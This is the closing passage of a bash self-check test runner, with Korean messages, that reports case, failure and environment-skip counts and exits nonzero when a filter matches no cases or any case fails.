    printf "필터 '%s'에 맞는 케이스 0개 — 빈 실행을 통과로 읽지 않는다(exit 1)\n" "$ONLY"
    exit 1
  fi
elif [[ $NSKIP -gt 0 ]]; then
  # 필터가 없는데 건너뜀이 있다 = 이 환경에서 준비할 수 없는 케이스(fmt-dirsource-link의 심볼릭 링크 — 위 [SKIP] 줄). 결과를 온전하다고 읽지 않도록 드러낸다
  printf '\n== 자기검사 요약: %d 케이스, 실패 %d · 환경 SKIP %d(위 [SKIP] 줄 — 이 실행은 그 케이스를 확인하지 않았다) ==\n' "$N" "$NF" "$NSKIP"
else
  printf '\n== 자기검사 요약: %d 케이스, 실패 %d ==\n' "$N" "$NF"
fi
if [[ $NF -gt 0 ]]; then
  printf '실패: %s\n' "${FAILED[*]}"
  exit 1
fi
exit 0
